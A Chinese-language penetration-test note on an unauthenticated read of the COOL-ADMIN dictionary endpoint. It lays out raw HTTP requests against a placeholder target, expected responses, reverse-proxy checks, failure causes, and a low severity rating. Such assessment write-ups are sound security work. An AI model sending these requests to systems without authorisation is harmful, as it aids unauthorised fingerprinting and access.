# COOL-ADMIN 字典接口匿名读取

## 适用对象
COOL-ADMIN（cool-admin-java 系，Spring Boot + Sa-Token，后台前端为 Vue SPA，页面标题
「COOL-ADMIN 一个很酷的后台管理系统开发框架」）。

## 前置条件
- 无需任何账号、Cookie、Sa-Token 或 Authorization 头。
- 能直连后端端口（典型 8000/8080/6324 等，本实例为 6324）。
- 若前端走网关，形如 `http://<HOST>:8081/api/...`（8090/8081 常见于 strip 前缀反代）。

## 请求

### 1) 基线：确认后端在线
```
GET / HTTP/1.1
Host: <TARGET>:6324
Accept: */*
Connection: close
```
预期：`HTTP/1.1 200 OK`，约 1KB 的 SPA 外壳，title 含 `COOL-ADMIN`。

### 2) 未认证读字典（核心）
```
GET /admin/dict/info/types HTTP/1.1
Host: <TARGET>:6324
Accept: */*
Connection: close
```
（不带 Cookie / Authorization）
预期：`HTTP/1.1 200 OK`，长度约 1.2KB：

```json
{"code":1000,"message":"success","data":[
  {"typeId":1,"parentId":null,"name":"串行-简单","id":1,"value":0},
  {"typeId":1,"parentId":null,"name":"会签","id":6,"value":5},
  {"typeId":2,"parentId":null,"name":"待提交","id":11,"value":0},
  {"typeId":2,"parentId":null,"name":"审批中","id":12,"value":1},
  {"typeId":2,"parentId":null,"name":"失效","id":17,"value":10}
]}
```
data 共 17 项：typeId=1 工作流流程类型 10 项 + typeId=2 流程实例状态 7 项。

### 3) 参数字段是否被消费（划分影响边界）
```
GET /admin/dict/info/types?typeId=2
GET /admin/dict/info/types?typeId=3
```
预期：两次响应与不带参数**逐字节相同**（本实例 1211B / md5 c729a22f3e64520ea09488311fbf79a4）
⇒ typeId 不被服务端消费，不存在「按类型取更多字典」的放大通道。

### 4) 检查 /api 前缀反代是否暴露同一面
```
GET /api/admin/dict/info/types HTTP/1.1
Host: <TARGET>:8081
Accept: */*
Connection: close
```
预期：200 + 与 6324 同端点**逐字节相同** ⇒ 8081 的 `/api` 为 strip `/api` 后反代到
6324 后端，同一匿名面在两个端口都在。

## 判据
- 无凭证 → 200 且 `code=1000` 且 data 为非空数组 = 未授权成立。
- 区分「设计放行」与「鉴权缺失」：抓前台 bundle，grep 该路径，若请求配置带
  `ignoreToken:!0`（或 `ignoreToken: true`），说明是开发者显式加入匿名白名单，属设计
  放行，仅可报低危信息泄露；不能据此升级。
- 若返回 `code` 为 401/1101/未登录类错误码 → 该部署已加鉴权，判否。

## 同批其他 ignoreToken 端点（本实例，供排除范围）
| 端点 | 响应 | 结论 |
|---|---|---|
| `/admin/base/comm/program` | 200 / 47B / `data:"Java"` | 常量，无信息量 |
| `/admin/base/comm/eps` | 200 / 45B / `data:null` | 恒 null，`?entity=`/`?path=` 变体 md5 相同，参数不消费 |
| `/admin/dict/info/types` | 200 / 1211B / 17 项 | 唯一有数据的一条，仍是枚举值 |

## 常见失败原因
1. 404 但根页仍是 COOL-ADMIN 标题：版本/前缀差异，改试 `/api/admin/dict/info/types`，
   或从 bundle 里 grep `/admin/dict` 取真实路径。
2. 401 / code≠1000：该部署关闭了该白名单端点。
3. 只有网关端口 200、后端端口连接超时：后端未对公网暴露，只测反代面即可。
4. 本机有 TUN/代理时易拿到假响应：改用 raw socket 绑定物理网卡，并先做负控
   （打 TEST-NET 192.0.2.123 应超时）+ 正控（根页 200）再下结论。

## 影响与定级
泄露内容仅为工作流字典枚举值，不含用户、订单、卡密、供应商等业务数据；无写入、无
越权读取、无放大通道。定级 low（信息泄露 / 未授权访问）。真实价值在指纹确认与反代面测绘。